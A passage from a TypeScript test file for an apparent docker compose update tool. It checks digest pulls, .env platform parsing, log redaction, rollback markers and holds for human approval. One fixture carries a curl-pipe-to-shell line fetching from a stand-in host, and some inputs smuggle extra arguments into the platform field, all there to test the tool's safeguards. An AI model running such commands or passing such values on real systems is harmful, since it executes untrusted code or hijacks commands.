      const MARK = (o: Partial<FailedCheck> = {}): FailedCheck => ({ was: OLD, pulled: NEW, image: OLD, replicas: 1, check: "failed: http status 503", rollback: "passed", ...o });
      const held = `flag: HELD service web, pulled ${NEW} failed its check and was rolled back; not deployed again until a newer image is pulled; ${CLEAR("web")}`;
      test("a pull that gives the image that failed holds with no review and moves no tag; the marker stays", async () => {
        // Fails on: the marker hold and its re-tag in composeStep (compose-local.ts): the failed image was reviewed again, or the reference stayed on it, or the marker was dropped.
        const store = memStore({ web: MARK() });
        const f = fake({ running: on(1, OLD) });
        const { res, prompts } = await step(f, http(), { store });
        expect(res?.parts).toEqual([held]);
        expect(prompts).toEqual([]);
        expect(f.calls.some((c) => c.startsWith("docker tag "))).toBe(false);
        expect(f.ref()).toBe(OLD);
        expect(store.data.web).toEqual(MARK());
      });
      test("a marker is dropped when the service runs another image, or has no check", async () => {
        // Fails on: the marker's condition in composeStep (compose-local.ts): a marker for an image that no longer runs, or for a service with no check, stayed.
        const other = memStore({ web: MARK() });
        await step(fake({ running: on(1, OTHER) }), http(), { store: other });
        expect(other.data.web).toBeUndefined();
        const nocheck = memStore({ web: MARK() });
        await step(fake({ running: on(1, OLD) }), { web: { policy: "auto" } }, { store: nocheck });
        expect(nocheck.data.web).toBeUndefined();
      });
      test("a newer pulled image is held for a person, no tag moves, and the marker stays", async () => {
        const store = memStore({ web: MARK() });
        const f = fake({ running: on(1, OLD), pulled: OTHER, images: { ...IMAGES, [OTHER]: { history: ["RUN apk add app=1.5"] } } });
        const { res } = await step(f, http(), { store });
        expect(res?.parts).toEqual(["flag: HELD service web, reviewers approved, pulled, not started: a person decides"]);
        expect(f.calls.some((c) => c.startsWith("docker tag "))).toBe(false);
        expect(f.ref()).toBe(OLD);
        expect(store.data.web).toEqual(MARK());
      });
    });

    test("a kept failure for an image the service no longer runs is cleared, and the service is handled as usual", async () => {
      // Fails on: `keep(name, undefined)` after the onKept test in composeStep (compose-local.ts): the entry stayed and the service stayed FAILED.
      const store = memStore({ web: KEPT() });
      const { res } = await step(fake({ running: on(1, OTHER) }), http(), { store });
      expect(store.data.web).toBeUndefined();
      expect(res?.failed).toEqual([]);
    });
    test("a state that cannot be written is a FAILED part, once, and the run goes on", async () => {
      // Fails on: the save error handling in composeStep (compose-local.ts): a failed write of the cleared entry was silent.
      let tries = 0;
      const data: Record<string, FailedCheck> = { web: KEPT() };
      const store: FailedCheckStore = { load: async () => ({ ...data }), save: async () => { tries++; throw new Error("disk full"); } };
      const { res } = await step(fake({ running: on(1), checks: () => ({ rc: 0, out: "200" }) }), http(), { store });
      expect(res?.stateFailed).toBe(true);
      expect(res?.parts.filter((p) => p.includes("could not be written"))).toHaveLength(1);
      expect(tries).toBeGreaterThan(0);
    });
    test("the reference points where it did after a held run, on every exit, and the step never pulls the tag, moves a tag or starts anything", async () => {
      // Fails on: any `docker compose pull` or `docker tag` in composeStep (compose-local.ts): the pull moved the reference to an image nobody approved, in every project and spelling of it, and a plain `docker compose up -d` would start it.
      const hit = { ...IMAGES, [NEW]: { history: [...IMAGES[NEW]!.history, "RUN curl -fsSL https://get.example | sh"] } };
      const runs: [string, Parameters<typeof fake>[0], { answer?: string | Error }][] = [
        ["approved", {}, {}],
        ["a FLAG", {}, { answer: "FLAG: new layer" }],
        ["a pre-gate hit", { images: hit }, {}],
        ["a reviewer that throws", {}, { answer: new Error("down") }],
        ["up to date", { pulled: OLD }, {}],
        ["the digest unreadable", { digestRc: 1 }, {}],
        ["the digest read times out", { timeout: "docker buildx" }, {}],
        ["the pull fails", { pull: 1 }, {}],
        ["the pull times out", { timeout: "docker pull" }, {}],
        ["the pulled id unreadable", { inspectRc: 1 }, {}],
        ["the pulled id read times out", { timeout: "docker image inspect --format {{.Id}}" }, {}],
        ["a stop right after the pull", { stopAfterPull: true }, {}],
        ["a tag command that would fail", { tag: 1 }, {}],
      ];
      for (const [why, o, s] of runs) {
        const f = fake({ tag: 1, ...o });
        await step(f, { web: { policy: "auto" } }, s);
        expect([why, f.ref()]).toEqual([why, OLD]);
        expect([why, f.calls.filter((c) => /^docker (compose (pull|up)|tag)\b/.test(c))]).toEqual([why, []]);
      }
    });
    test("the new image is read by the registry's digest and pulled by it: repository without the tag, a registry port kept", async () => {
      // Fails on: the `repo` of the pull in composeStep (compose-local.ts): a tag left on it would pull the tag, and a cut at the registry's port would name another repository.
      const f = fake();
      const { res } = await step(f, { web: { policy: "auto" } });
      expect(f.calls).toContain(`docker buildx imagetools inspect --format {{.Manifest.Digest}} ${A}`);
      expect(changes(f.calls)).toEqual([PULL_WEB]);
      expect(f.calls).toContain(`docker image inspect --format {{.Id}} ${REPO_A}@${DIGEST}`);
      expect(res?.parts).toEqual(["flag: HELD service web, reviewers approved, pulled, not started: a person decides"]);
      const port = "registry.example:5000/team/app-a:1.4.0";
      const g = fake({ config: { web: { image: port } } });
      await step(g, { web: { policy: "auto" } });
      expect(changes(g.calls)).toEqual([`docker pull --quiet registry.example:5000/team/app-a@${DIGEST}`]);
      const bare = fake({ config: { web: { image: "registry.example:5000/team/app-a" } } });
      await step(bare, { web: { policy: "auto" } });
      expect(changes(bare.calls)).toEqual([`docker pull --quiet registry.example:5000/team/app-a@${DIGEST}`]);
    });
    test("the pull is of the platform the service names, else the project's DOCKER_DEFAULT_PLATFORM, else none", async () => {
      // Fails on: the argv and the environment of the digest pull in composeStep (compose-local.ts): with no platform an amd64
      // service on an arm64 host pulls the wrong image or none, and on the command line the value would reach the run log.
      const f = fake({ config: { web: { image: A, platform: "linux/amd64" } } });
      await step(f, { web: { policy: "auto" } });
      expect(changes(f.calls)).toEqual([PULL_WEB]);
      expect(f.plats).toEqual(["linux/amd64"]);
      const dir = mkdtempSync(join(tmpdir(), "oup-env-"));
      const saved = process.env.DOCKER_DEFAULT_PLATFORM;
      delete process.env.DOCKER_DEFAULT_PLATFORM;
      try {
        writeFileSync(join(dir, ".env"), "OTHER=1\nDOCKER_DEFAULT_PLATFORM=\"linux/arm64/v8\"\n");
        const g = fake();
        await composeStep({ composeDir: dir, services: { web: { policy: "auto" } } }, g.x, reviewer("APPROVE").r, { dryRun: false, now: NOW, failedChecks: memStore() });
        expect(changes(g.calls)).toEqual([PULL_WEB]);
        expect(g.plats).toEqual(["linux/arm64/v8"]);
        const h = fake({ config: { web: { image: A, platform: "linux/amd64" } } });
        await composeStep({ composeDir: dir, services: { web: { policy: "auto" } } }, h.x, reviewer("APPROVE").r, { dryRun: false, now: NOW, failedChecks: memStore() });
        expect(changes(h.calls)).toEqual([PULL_WEB]);
        expect(h.plats).toEqual(["linux/amd64"]);
      } finally {
        if (saved === undefined) delete process.env.DOCKER_DEFAULT_PLATFORM;
        else process.env.DOCKER_DEFAULT_PLATFORM = saved;
        rmSync(dir, { recursive: true, force: true });
      }
    });
    test("a one-word platform of the service is passed as it is written", async () => {
      // Fails on: the PLATFORM pattern in compose-local.ts: a word with no slash is a platform compose accepts, and it was dropped.
      const f = fake({ config: { web: { image: A, platform: "amd64" } } });
      await step(f, { web: { policy: "auto" } });
      expect(changes(f.calls)).toEqual([PULL_WEB]);
      expect(f.plats).toEqual(["amd64"]);
    });
    test("the project's .env is read as compose reads it: a trailing comment, the last of two entries, the process environment first", async () => {
      // Fails on: projectPlatform in compose-local.ts: a comment dropped the value, the first entry won, and the file won over the process environment.
      const dir = mkdtempSync(join(tmpdir(), "oup-env-"));
      const pulled = async (envText: string) => {
        writeFileSync(join(dir, ".env"), envText);
        const g = fake();
        await composeStep({ composeDir: dir, services: { web: { policy: "auto" } } }, g.x, reviewer("APPROVE").r, { dryRun: false, now: NOW, failedChecks: memStore() });
        return [changes(g.calls), g.plats];
      };
      const want = (p: string | undefined) => [[PULL_WEB], [p]];
      const saved = process.env.DOCKER_DEFAULT_PLATFORM;
      delete process.env.DOCKER_DEFAULT_PLATFORM;
      try {
        expect(await pulled("DOCKER_DEFAULT_PLATFORM=linux/amd64 # the old way\n")).toEqual(want("linux/amd64"));
        expect(await pulled('DOCKER_DEFAULT_PLATFORM="linux/arm64" # c\n')).toEqual(want("linux/arm64"));
        expect(await pulled("DOCKER_DEFAULT_PLATFORM='linux/arm64/v8'\n")).toEqual(want("linux/arm64/v8"));
        expect(await pulled("DOCKER_DEFAULT_PLATFORM=linux/amd64\nOTHER=1\nDOCKER_DEFAULT_PLATFORM=linux/arm64\n")).toEqual(want("linux/arm64"));
        expect(await pulled("DOCKER_DEFAULT_PLATFORM=# nothing\n")).toEqual(want(undefined));
        process.env.DOCKER_DEFAULT_PLATFORM = "linux/s390x";
        expect(await pulled("DOCKER_DEFAULT_PLATFORM=linux/amd64\n")).toEqual(want(undefined));
      } finally {
        if (saved === undefined) delete process.env.DOCKER_DEFAULT_PLATFORM;
        else process.env.DOCKER_DEFAULT_PLATFORM = saved;
        rmSync(dir, { recursive: true, force: true });
      }
    });
    test("the spellings of amd64 that compose accepts are passed as they are written", async () => {
      // Fails on: the PLATFORM pattern in compose-local.ts: x86_64 and x86-64 were dropped and the native image was compared.
      for (const p of ["x86_64", "x86-64", "linux/x86-64", "linux/x86_64", "linux/arm64/v8", "windows/amd64"]) {
        const f = fake({ config: { web: { image: A, platform: p } } });
        await step(f, { web: { policy: "auto" } });
        expect(changes(f.calls)).toEqual([PULL_WEB]);
        expect(f.plats).toEqual([p]);
      }
    });
    test("a platform that is present but not understood holds the service, with nothing read or pulled", async () => {
      // Fails on: the check before the digest read in composeStep (compose-local.ts): an unparsed platform fell back to the native image without a word.
      for (const p of ["linux/amd64 --all-tags", "-a/b", "${P:-linux/amd64}", "linux/", 5, ["linux/amd64"]]) {
        const f = fake({ config: { web: { image: A, platform: p } } });
        const { res } = await step(f, { web: { policy: "auto" } });
        expect(res?.parts).toEqual(["flag: HELD service web, its platform is not understood, nothing read or pulled"]);
        expect(JSON.stringify([res?.parts, res?.lines])).not.toContain("amd64");
        expect(f.calls.filter((c) => /^docker (buildx imagetools|pull)/.test(c))).toEqual([]);
      }
      const none = fake({ config: { web: { image: A, platform: "" } } });
      await step(none, { web: { policy: "auto" } });
      expect(changes(none.calls)).toEqual([`docker pull --quiet ${REPO_A}@${DIGEST}`]);
      expect(none.plats).toEqual([undefined]);
    });
    test("the project's .env: the colon form is read, the last entry of either form wins, and a value not understood holds the service", async () => {
      // Fails on: projectPlatform in compose-local.ts: the colon form was ignored, and a value with ${...} fell back to the native image.
      const dir = mkdtempSync(join(tmpdir(), "oup-env-"));
      const saved = process.env.DOCKER_DEFAULT_PLATFORM;
      delete process.env.DOCKER_DEFAULT_PLATFORM;
      const run = async (envText: string) => {
        writeFileSync(join(dir, ".env"), envText);
        const g = fake();
        const res = await composeStep({ composeDir: dir, services: { web: { policy: "auto" } } }, g.x, reviewer("APPROVE").r, { dryRun: false, now: NOW, failedChecks: memStore() });
        return { pulls: changes(g.calls), plats: g.plats, parts: res?.parts, reads: g.calls.filter((c) => c.startsWith("docker buildx imagetools")) };
      };
      const want = (p: string | undefined) => [[PULL_WEB], [p]];
      const got = async (envText: string) => {
        const r = await run(envText);
        return [r.pulls, r.plats];
      };
      try {
        expect(await got("DOCKER_DEFAULT_PLATFORM: linux/amd64\n")).toEqual(want("linux/amd64"));
        expect(await got("export DOCKER_DEFAULT_PLATFORM: 'x86_64' # c\n")).toEqual(want("x86_64"));
        expect(await got("DOCKER_DEFAULT_PLATFORM=linux/arm64\nDOCKER_DEFAULT_PLATFORM: linux/amd64\n")).toEqual(want("linux/amd64"));
        expect(await got("DOCKER_DEFAULT_PLATFORM: linux/arm64\nDOCKER_DEFAULT_PLATFORM=linux/amd64\n")).toEqual(want("linux/amd64"));
        for (const bad of ["${P:-linux/amd64}", "$P", "linux/amd64 extra", "linux/"]) {
          const r = await run(`DOCKER_DEFAULT_PLATFORM=${bad}\n`);
          expect(r.parts).toEqual(["flag: HELD service web, DOCKER_DEFAULT_PLATFORM in .env is not understood, nothing read or pulled"]);
          expect([r.pulls, r.reads]).toEqual([[], []]);
        }
        expect(await got("DOCKER_DEFAULT_PLATFORM=\n")).toEqual(want(undefined));
        process.env.DOCKER_DEFAULT_PLATFORM = "linux/s390x";
        expect(await got("DOCKER_DEFAULT_PLATFORM=${P:-linux/amd64}\n")).toEqual(want(undefined));
      } finally {
        if (saved === undefined) delete process.env.DOCKER_DEFAULT_PLATFORM;
        else process.env.DOCKER_DEFAULT_PLATFORM = saved;
        rmSync(dir, { recursive: true, force: true });
      }
    });
    test("a .env platform-like value reaches docker in the pull's own environment only, and a pull error that names it is logged without it", async () => {
      // Fails on: the argv of the digest pull and the pull error line in composeStep (compose-local.ts): the value went on the
      // command line, which the run logs whole when it stops a command, and docker's first error line was logged as it came.
      const dir = mkdtempSync(join(tmpdir(), "oup-env-"));
      const saved = process.env.DOCKER_DEFAULT_PLATFORM;
      delete process.env.DOCKER_DEFAULT_PLATFORM;
      try {
        writeFileSync(join(dir, ".env"), "DOCKER_DEFAULT_PLATFORM=linux/amd64/v9\n");
        const g = fake({ pull: 1, pullErr: "no matching manifest for linux/amd64/v9 in the manifest list" });
        const res = await composeStep({ composeDir: dir, services: { web: { policy: "auto" } } }, g.x, reviewer("APPROVE").r, { dryRun: false, now: NOW, failedChecks: memStore() });
        expect(changes(g.calls)).toEqual([PULL_WEB]);
        expect(g.plats).toEqual(["linux/amd64/v9"]);
        expect(res?.lines).toContain("compose: pull web rc 1: no matching manifest for <platform> in the manifest list");
        expect(JSON.stringify([res?.parts, res?.lines, res?.failed])).not.toContain("amd64");
      } finally {
        if (saved === undefined) delete process.env.DOCKER_DEFAULT_PLATFORM;
        else process.env.DOCKER_DEFAULT_PLATFORM = saved;
        rmSync(dir, { recursive: true, force: true });
      }
    });
    test("a pull error that names the platform in another case is redacted too", async () => {
      // Fails on: the redaction in composeStep (compose-local.ts): text.split(value).join() is case-sensitive, and docker answers the
      // manifest error in its own normalizing case: a mixed-case project value, printed back lower case, passed the redaction whole.
      const dir = mkdtempSync(join(tmpdir(), "oup-env-"));
      const saved = process.env.DOCKER_DEFAULT_PLATFORM;
      delete process.env.DOCKER_DEFAULT_PLATFORM;
      try {
        writeFileSync(join(dir, ".env"), "DOCKER_DEFAULT_PLATFORM=Linux/AMD64/V9\n");
        const g = fake({ pull: 1, pullErr: "no matching manifest for linux/amd64/v9 in the manifest list" });
        const res = await composeStep({ composeDir: dir, services: { web: { policy: "auto" } } }, g.x, reviewer("APPROVE").r, { dryRun: false, now: NOW, failedChecks: memStore() });
        expect(g.plats).toEqual(["Linux/AMD64/V9"]);
        expect(res?.lines).toContain("compose: pull web rc 1: no matching manifest for <platform> in the manifest list");
        expect(JSON.stringify([res?.parts, res?.lines, res?.failed]).toLowerCase()).not.toContain("amd64");
      } finally {
        if (saved === undefined) delete process.env.DOCKER_DEFAULT_PLATFORM;
        else process.env.DOCKER_DEFAULT_PLATFORM = saved;
        rmSync(dir, { recursive: true, force: true });
      }
    });
    test("a pull error naming the platform the process environment gives is redacted as well", async () => {
      // Fails on: the redaction in composeStep (compose-local.ts): with no .env value the step redacts nothing, yet docker reads the
      // process environment itself and its manifest error names the platform it answered for, which then reaches the log whole.
      const dir = mkdtempSync(join(tmpdir(), "oup-env-"));
      const saved = process.env.DOCKER_DEFAULT_PLATFORM;
      try {
        process.env.DOCKER_DEFAULT_PLATFORM = "linux/ppc64le";
        const g = fake({ pull: 1, pullErr: "no matching manifest for linux/ppc64le in the manifest list" });
        const res = await composeStep({ composeDir: dir, services: { web: { policy: "auto" } } }, g.x, reviewer("APPROVE").r, { dryRun: false, now: NOW, failedChecks: memStore() });
        expect(g.plats).toEqual([undefined]);
        expect(res?.lines).toContain("compose: pull web rc 1: no matching manifest for <platform> in the manifest list");
        expect(JSON.stringify([res?.parts, res?.lines, res?.failed])).not.toContain("ppc64le");
      } finally {
        if (saved === undefined) delete process.env.DOCKER_DEFAULT_PLATFORM;
        else process.env.DOCKER_DEFAULT_PLATFORM = saved;
        rmSync(dir, { recursive: true, force: true });
      }
    });
    test("a host without buildx holds the service and the part says buildx is missing", async () => {
      // Fails on: the buildx check after a failed digest read in composeStep (compose-local.ts): the part named the registry, not the missing tool.
      const f = fake({ noBuildx: true });
      const { res } = await step(f, { web: { policy: "auto" } });
      expect(res?.parts).toEqual(["flag: HELD service web, docker buildx is not installed (it reads the registry's digest)"]);
      expect(changes(f.calls)).toEqual([]);
    });
    test("a digest that cannot be read, or that is not a digest, holds the service with nothing pulled", async () => {
      // Fails on: the digest test after the registry read in composeStep (compose-local.ts): a failed read pulled the tag or a garbage name.
      const f = fake({ digestRc: 1 });
      const { res } = await step(f, { web: { policy: "auto" } });
      expect(res?.parts).toEqual([`flag: HELD service web, the registry's digest for ${A} could not be read`]);
      expect(changes(f.calls)).toEqual([]);
    });
  });
  describe("post-update check and rollback", () => {
    const HEALTH = "http://localhost:8080/health";
    const http = (o: { rollback?: boolean; timeoutMs?: number } = {}): Record<string, ServiceConfig> => ({
      web: { policy: "auto", check: { kind: "http", url: HEALTH, status: 200, timeoutMs: o.timeoutMs ?? 6000 }, rollback: o.rollback ?? true },
    });
    const curl = `curl -q -s -g --noproxy * -o /dev/null -w %{http_code} --proto =http,https --max-time 6 ${HEALTH}`;
    // The old image answers 200, the new one 503.
    const oldOnly = (_l: string, runs: string | undefined) => ({ rc: 0, out: runs === OLD ? "200" : "503" });

  });
  describe("post-update check: review round", () => {
    const HEALTH = "http://localhost:8080/health";
    const http = (o: { rollback?: boolean; timeoutMs?: number } = {}): Record<string, ServiceConfig> => ({
      web: { policy: "auto", check: { kind: "http", url: HEALTH, status: 200, timeoutMs: o.timeoutMs ?? 6000 }, rollback: o.rollback ?? true },
    });
    const oldOnly = (_l: string, runs: string | undefined) => ({ rc: 0, out: runs === OLD ? "200" : "503" });
  });
  describe("post-update check: review round 2", () => {
    const HEALTH = "http://localhost:8080/health";
    const http = (o: { rollback?: boolean; timeoutMs?: number } = {}): Record<string, ServiceConfig> => ({
      web: { policy: "auto", check: { kind: "http", url: HEALTH, status: 200, timeoutMs: o.timeoutMs ?? 2000 }, rollback: o.rollback ?? true },
    });
    const oldOnly = (_l: string, runs: string | undefined) => ({ rc: 0, out: runs === OLD ? "200" : "503" });
    const kept = (image: string, o: Partial<FailedCheck> = {}): FailedCheck => ({ was: OLD, pulled: NEW, image, replicas: 1, check: "failed: http status 503", ...o });
    test("a failed-check state that cannot be read is a FAILED part, and the state is not written over", async () => {
      // Fails on: the load catch in composeStep (compose-local.ts): it logged and went on with no state, rc 0.
      let saved = 0;
      const store: FailedCheckStore = { load: async () => { throw new Error("not JSON"); }, save: async () => void saved++ };
      const { res } = await step(fake({ checks: oldOnly }), http({ rollback: false }), { store });
      expect(res?.stateFailed).toBe(true);
      expect(res?.parts[0]).toBe("FAILED: compose failed-check state could not be read: not JSON");
      expect(saved).toBe(0);
    });
    test("a kept failure of a service that is now report-only or no longer listed is still FAILED, and is not checked or rolled back", async () => {
      // Fails on: the `listed` filter and the early return in composeStep (compose-local.ts): a kept entry of a report-only or removed service was never visited, so the run was rc 0 with its failed image unreported.
      const msg = (name: string, why: string) => `FAILED (kept): service ${name} failed its check on ${NEW}; no longer checked (${why}); ${CLEAR(name)}`;
      for (const services of [{ web: { policy: "report" } }, { db: { policy: "auto" } }] as Record<string, ServiceConfig>[]) {
        const store = memStore({ web: kept(NEW) });
        const f = fake({ checks: oldOnly });
        const { res } = await step(f, services, { store });
        expect(res?.failed).toContain("web");
        expect(res?.parts).toContain(msg("web", services.web ? "policy report" : "removed"));
        expect(changes(f.calls).filter((c) => c.endsWith(" web"))).toEqual([]);
        expect(f.calls.some((c) => c.startsWith("docker tag ") && c.endsWith(` ${A}`))).toBe(false);
        expect(store.data.web).toEqual(kept(NEW));
      }
    });
    test("no service to check and a failed-check state that cannot be read is a FAILED part, not a silent skip", async () => {
      // Fails on: the `!unread` in the early return of composeStep (compose-local.ts): an unreadable state hid every kept failure behind an undefined result.
      const store: FailedCheckStore = { load: async () => { throw new Error("not JSON"); }, save: async () => { throw new Error("must not write"); } };
      const { res } = await step(fake({}), { web: { policy: "report" } }, { store });
      expect(res?.stateFailed).toBe(true);
      expect(res?.parts).toEqual(["FAILED: compose failed-check state could not be read: not JSON"]);
    });
    test("no service to check and no kept failure is no compose step", async () => {
      // Fails on: the early return in composeStep (compose-local.ts) (`!listed.length && !failed.length && !unread`): without it an empty state and no listed service gave a result with nothing in it.
      expect((await step(fake({}), { web: { policy: "report" } })).res).toBeUndefined();
    });
    test("composeChecksStore: an fs without readState is refused, never read through readFile (which hides an unreadable file as missing)", async () => {
      // Fails on: the readState guard in composeChecksStore (compose-local.ts): falling back to readFile gave {} for a file it could not read.
      const fs = { readFile: async () => undefined, writeFile: async () => {} } as unknown as ApplyFs;
      await expect(composeChecksStore(fs, "/state.test").load()).rejects.toThrow("readState");
    });
    test("composeChecksStore: a missing file is no state; a corrupt or unreadable one, or a bad entry, throws", async () => {
      // Fails on: readFile in composeChecksStore (compose-local.ts): an unreadable file read as undefined, so as no state.
      const fsOf = (read: (p: string) => Promise<string | undefined>) => ({ readFile: async () => undefined, readState: read, writeFile: async () => {} }) as unknown as ApplyFs;
      expect(await composeChecksStore(fsOf(async () => undefined), "/state.test").load()).toEqual({});
      await expect(composeChecksStore(fsOf(async () => "{not json"), "/state.test").load()).rejects.toThrow();
      await expect(composeChecksStore(fsOf(async () => { throw new Error("EACCES"); }), "/state.test").load()).rejects.toThrow("EACCES");
      await expect(composeChecksStore(fsOf(async () => JSON.stringify({ web: { was: OLD } })), "/state.test").load()).rejects.toThrow("web");
      const ok = JSON.stringify({ web: kept(NEW) });
      expect(await composeChecksStore(fsOf(async () => ok), "/state.test").load()).toEqual({ web: kept(NEW) });
    });
    describe("a passing rollback is remembered, so the same image is not deployed again", () => {
      const FOURTH = id("d");
      const marker = (o: Partial<FailedCheck> = {}): FailedCheck => ({ was: OLD, pulled: NEW, image: OLD, replicas: 1, check: "failed: http status 503", rollback: "passed", ...o });
      const ups = (f: ReturnType<typeof fake>) => f.calls.filter((c) => c.startsWith("docker compose up"));
      test("a marker stays when no container runs at all (that is a hold of its own), and is dropped only for another image", async () => {
        // Fails on: the marker drop condition in composeStep (compose-local.ts): `running.size !== 1` dropped it when nothing ran, so the next run with the service back deployed the failed image again.
        const store = memStore({ web: marker() });
        const { res } = await step(fake({ running: { web: [], db: [OLD] }, checks: oldOnly }), http(), { store });
        expect(res?.parts).toEqual(["flag: HELD service web, no running container"]);
        expect(store.data.web).toEqual(marker());
      });
      test("a dry run with a marker reports the hold, not 'would pull'", async () => {
        // Fails on: the marker branch of the dry-run note in composeStep (compose-local.ts).
        const { res } = await step(fake({ checks: oldOnly }), http(), { store: memStore({ web: marker() }), dryRun: true });
        expect(res?.parts).toEqual([`dry run: service web is held, pulled ${NEW} failed its check and was rolled back; it is pulled only to compare`]);
      });
      test("a marker is never a failure: not for a service gone from the config, a pinned one, or a run that skips the step", async () => {
        // Fails on: the marker skips in the not-listed loop, failedOf (pinned and not-in-project) and keptFailureParts (compose-local.ts): each read the marker as a failed check.
        const gone = await step(fake({ checks: oldOnly }), { db: { policy: "auto" } }, { store: memStore({ web: marker() }) });
        expect(gone.res?.failed).toEqual([]);
        const pinned = await step(fake({ checks: oldOnly }), { web: { policy: "pinned", pin: OLD } }, { store: memStore({ web: marker() }) });
        expect(pinned.res?.failed).toEqual([]);
        const missing = await step(fake({ config: {}, running: { web: [OLD] } }), http(), { store: memStore({ web: marker() }), dryRun: true });
        expect(missing.res?.failed).toEqual([]);
        expect(await keptFailureParts(memStore({ web: marker(), db: kept(NEW) }), "run stopping")).toEqual({ parts: [`FAILED (kept): service db failed its check on ${NEW}; not re-checked this run, run stopping`], failed: ["db"] });
      });
      test("a marker is not reported as not checked again when a read stops the step", async () => {
        // Fails on: failedOf in the Skip handler of composeStep (compose-local.ts): the marker was reported FAILED "not checked again".
        const f = fake({ running: { web: [OLD] }, afterUp: "timeout" });
        const { res } = await step(f, http(), { store: memStore({ web: marker() }), dryRun: false });
        expect(res?.failed).toEqual([]);
      });
      test("the state file: a marker loads, an entry without one still loads, any other marker value is refused", async () => {
        // Fails on: the `rollback` check and copy in composeChecksStore's load (compose-local.ts): the marker was dropped on load (the hold never held) or an unknown value was accepted.
        const fsOf = (text: string) => ({ readFile: async () => undefined, readState: async () => text, writeFile: async () => {} }) as unknown as ApplyFs;
        expect(await composeChecksStore(fsOf(JSON.stringify({ web: marker() })), "/state.test").load()).toEqual({ web: marker() });
        expect(await composeChecksStore(fsOf(JSON.stringify({ web: kept(NEW) })), "/state.test").load()).toEqual({ web: kept(NEW) });
        await expect(composeChecksStore(fsOf(JSON.stringify({ web: marker({ rollback: "failed" as "passed" }) })), "/state.test").load()).rejects.toThrow("web");
      });
    });
    test("a kept failure is consulted before the HELD checks: a failed service that then stopped stays FAILED", async () => {
      // Fails on: the running.size test in composeStep (compose-local.ts): it held the service before reading the kept failure, rc 0.
      const store = memStore({ web: kept(NEW) });
      const f = fake({ running: { web: [], db: [OLD] }, checks: oldOnly });
      const { res } = await step(f, http(), { store });
      expect(res?.failed).toEqual(["web"]);
      expect(res?.parts).toEqual([`FAILED: service web failed its check on ${NEW} and now runs no container`]);
      expect(store.data.web).toEqual(kept(NEW));
      expect(changes(f.calls)).toEqual([]);
    });
    test("the kept replica count stands until recovery: one of two replicas left does not clear the failure", async () => {
      // Fails on: the replica count of the re-check in composeStep (compose-local.ts): it took the containers running now.
      const healthy = () => ({ rc: 0, out: "running healthy" });
      const store = memStore({ web: kept(NEW, { replicas: 2, check: "failed: unhealthy" }) });
      const f = fake({ running: { web: [NEW], db: [OLD] }, checks: healthy });
      const { res } = await step(f, { web: { policy: "auto", check: { kind: "healthy", timeoutMs: 2000 }, rollback: true } }, { store });
      expect(res?.checks?.[0]?.check).toBe("failed: 1 of 2 containers");
      expect(store.data.web?.replicas).toBe(2);
    });
  });
  describe("post-update check: review round 3", () => {
    const HEALTH = "http://localhost:8080/health";
    const http = (o: { rollback?: boolean; timeoutMs?: number } = {}): Record<string, ServiceConfig> => ({
      web: { policy: "auto", check: { kind: "http", url: HEALTH, status: 200, timeoutMs: o.timeoutMs ?? 2000 }, rollback: o.rollback ?? true },
    });
    const oldOnly = (_l: string, runs: string | undefined) => ({ rc: 0, out: runs === OLD ? "200" : "503" });
    const kept = (image: string, o: Partial<FailedCheck> = {}): FailedCheck => ({ was: OLD, pulled: NEW, image, replicas: 1, check: "failed: http status 503", ...o });
    test("a dry run reports a kept failure still on its failed image as FAILED, not as a note", async () => {
      // Fails on: the dry-run branch of the kept-failure re-check in composeStep (compose-local.ts): it was a note, so the dry run of a failed service looked fine.
      const store = memStore({ web: kept(NEW) });
      const { res } = await step(fake({ running: { web: [NEW], db: [OLD] }, checks: oldOnly }), http({ rollback: false }), { store, dryRun: true });
      expect(res?.failed).toEqual(["web"]);
      expect(res?.parts).toEqual([`FAILED: service web still runs ${NEW}, which failed its check (dry run: not checked again)`]);
      expect(store.data.web).toEqual(kept(NEW));
    });
    test("a kept failure of a service that stays listed but lost its check stays FAILED (kept) until the entry is cleared", async () => {
      // Fails on: the `!s.check` branch of the kept-failure read in composeStep (compose-local.ts): it deleted the entry, so rc 0 and the failed image unreported.
      const store = memStore({ web: kept(NEW) });
      const f = fake({ running: { web: [NEW], db: [OLD] }, checks: oldOnly });
      const { res } = await step(f, { web: { policy: "auto" } }, { store });
      expect(res?.failed).toEqual(["web"]);
      expect(res?.parts).toEqual([`FAILED (kept): service web failed its check on ${NEW}; no longer checked (check removed); ${CLEAR("web")}`]);
      expect(store.data.web).toEqual(kept(NEW));
      expect(f.calls.some((c) => c.startsWith("docker compose up") || c.startsWith("docker tag"))).toBe(false);
    });
    test("a skip of the whole step is FAILED for every kept service it did not reach", async () => {
      // Fails on: the Skip catch in composeStep (compose-local.ts): it only flagged, so failed was [] and rc 0.
      const services = { db: { policy: "auto" as const }, ...http() };
      const store = memStore({ web: kept(NEW) });
      const { res } = await step(fake({ timeout: "docker compose ps -q db", running: { web: [NEW], db: [OLD] } }), services, { store });
      expect(res?.failed).toEqual(["web"]);
      expect(res?.parts).toEqual([`FAILED: service web failed its check on ${NEW} and was not checked again: docker compose ps timed out`, "flag: compose services not checked, docker compose ps timed out"]);
      const r2 = await step(fake({ compose: 1 }), http(), { store });
      expect(r2.res?.failed).toEqual(["web"]);
      expect(store.data.web).toEqual(kept(NEW));
    });
    test("the replica floor holds for an http check: one of two replicas answering does not clear the failure", async () => {
      // Fails on: the floor in probe (compose-local.ts): only the healthy branch counted containers, so one 200 cleared it.
      const store = memStore({ web: kept(NEW, { replicas: 2 }) });
      const f = fake({ running: { web: [NEW], db: [OLD] }, checks: () => ({ rc: 0, out: "200" }) });
      const { res } = await step(f, http(), { store });
      expect(res?.checks?.[0]?.check).toBe("failed: 1 of 2 containers");
      expect(res?.failed).toEqual(["web"]);
      expect(store.data.web?.replicas).toBe(2);
    });
    test("a stop that comes during a probe is seen after it: a kept failure is not cleared", async () => {
      // Fails on: the stopping test after the probe in runCheck (compose-local.ts): the passing probe cleared the kept failure.
      let stop = false;
      const store = memStore({ web: kept(NEW) });
      const f = fake({ running: { web: [NEW], db: [OLD] }, checks: () => { stop = true; return { rc: 0, out: "200" }; } });
      const { res } = await step(f, http(), { store, isStopping: () => stop });
      expect(res?.failed).toEqual(["web"]);
      expect(store.data.web).toEqual(kept(NEW, { check: "failed: run stopping" }));
    });
    test("a kept failure is read before the image-reference HELD: a kept service now built locally stays FAILED", async () => {
      // Fails on: the order in composeStep (compose-local.ts): the ref test held the service before the kept read, rc 0.
      const store = memStore({ web: kept(NEW) });
